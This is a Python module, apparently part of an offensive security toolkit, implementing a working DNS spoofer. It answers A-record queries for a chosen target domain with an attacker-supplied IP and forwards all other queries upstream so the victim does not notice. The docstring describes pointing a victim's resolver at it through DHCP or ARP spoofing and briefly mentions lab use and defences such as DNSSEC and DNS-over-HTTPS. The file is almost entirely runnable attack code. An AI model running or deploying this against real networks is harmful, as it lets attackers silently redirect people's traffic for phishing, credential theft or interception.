"""DNS spoofer — a cross-platform rogue DNS resolver.

Rewritten from the 2022 Linux-only version (which rewrote DNS answers inline via
NetfilterQueue + iptables). This is now a small authoritative-ish resolver built
on ``dnslib`` and a UDP socket, so it runs on Windows, macOS and Linux.

How it's used in a lab: point the victim's DNS at this host (via DHCP, a static
resolver setting, or ARP spoof + a :53 redirect). Queries for the target domain
get the attacker's IP; everything else is forwarded to a real upstream resolver
so the victim's other traffic keeps working.

Binding port 53 needs admin/root on every OS; pass a high ``port`` for a
non-privileged lab test.

Defence: DNSSEC, DNS-over-HTTPS/TLS, and not trusting the resolver handed to you
on an untrusted network.
"""

from __future__ import annotations

import socketserver

from dnslib import QTYPE, RR, A, DNSRecord

from ..console import console


def build_reply(query_bytes: bytes, target_domain: str, redirect_ip: str,
                upstream: str = "8.8.8.8") -> bytes:
    """Return the DNS reply bytes for *query_bytes*.

    A-record queries whose name contains *target_domain* are answered with
    *redirect_ip*; anything else is forwarded to *upstream*. Pure function (no
    socket of its own beyond the upstream forward), so it is unit-testable.
    """
    request = DNSRecord.parse(query_bytes)
    qname = str(request.q.qname).rstrip(".")
    is_a = request.q.qtype == QTYPE.A

    if is_a and target_domain.lower() in qname.lower():
        reply = request.reply()
        reply.add_answer(RR(request.q.qname, QTYPE.A, rdata=A(redirect_ip), ttl=60))
        console.print(f"[accent][+] Spoofing[/accent] [info]{qname}[/info] -> [err]{redirect_ip}[/err]")
        return reply.pack()

    # Not our target — relay the real answer so the victim stays functional.
    try:
        return request.send(upstream, 53, timeout=3)
    except Exception as exc:  # upstream unreachable: return an empty reply
        console.print(f"[warn]Upstream {upstream} failed for {qname}: {exc}[/warn]")
        return request.reply().pack()


def _make_handler(target_domain: str, redirect_ip: str, upstream: str):
    class Handler(socketserver.BaseRequestHandler):
        def handle(self) -> None:
            data, sock = self.request
            try:
                reply = build_reply(data, target_domain, redirect_ip, upstream)
                sock.sendto(reply, self.client_address)
            except Exception as exc:  # never let one bad packet kill the server
                console.print(f"[warn]Dropped a malformed query: {exc}[/warn]")

    return Handler


def run(target_domain: str, redirect_ip: str, upstream: str = "8.8.8.8",
        host: str = "0.0.0.0", port: int = 53) -> None:
    """Serve rogue DNS until Ctrl+C. Binding :53 needs admin/root."""
    handler = _make_handler(target_domain, redirect_ip, upstream)
    try:
        server = socketserver.UDPServer((host, port), handler)
    except PermissionError:
        console.print(f"[err]Binding {host}:{port} needs admin/root. "
                      f"Re-run elevated, or pass a high port for a lab test.[/err]")
        return
    console.print(
        f"[info]Rogue DNS on [bold]{host}:{port}[/bold] — "
        f"[info]{target_domain}[/info] -> [err]{redirect_ip}[/err], "
        f"else forwarding to {upstream}. Ctrl+C to stop.[/info]"
    )
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        console.print("\n[ok]DNS spoofer stopped.[/ok]")
    finally:
        server.server_close()
